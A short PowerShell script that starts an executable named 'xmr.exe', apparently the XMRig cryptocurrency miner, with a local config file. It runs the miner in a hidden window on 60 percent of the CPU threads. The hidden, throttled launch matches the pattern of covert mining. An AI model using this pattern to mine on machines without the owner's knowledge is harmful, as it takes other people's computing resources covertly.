$TotalThreads = [Environment]::ProcessorCount
$Percentage = 60
$UseThreads = [Math]::Max(1, [Math]::Floor($TotalThreads * $Percentage / 100))

$XMRig = Join-Path $PSScriptRoot "xmr.exe"
$Config = Join-Path $PSScriptRoot "config.json"

Start-Process -FilePath $XMRig `
    -ArgumentList "-c `"$Config`" -t $UseThreads" `
    -WorkingDirectory $PSScriptRoot `
    -WindowStyle Hidden
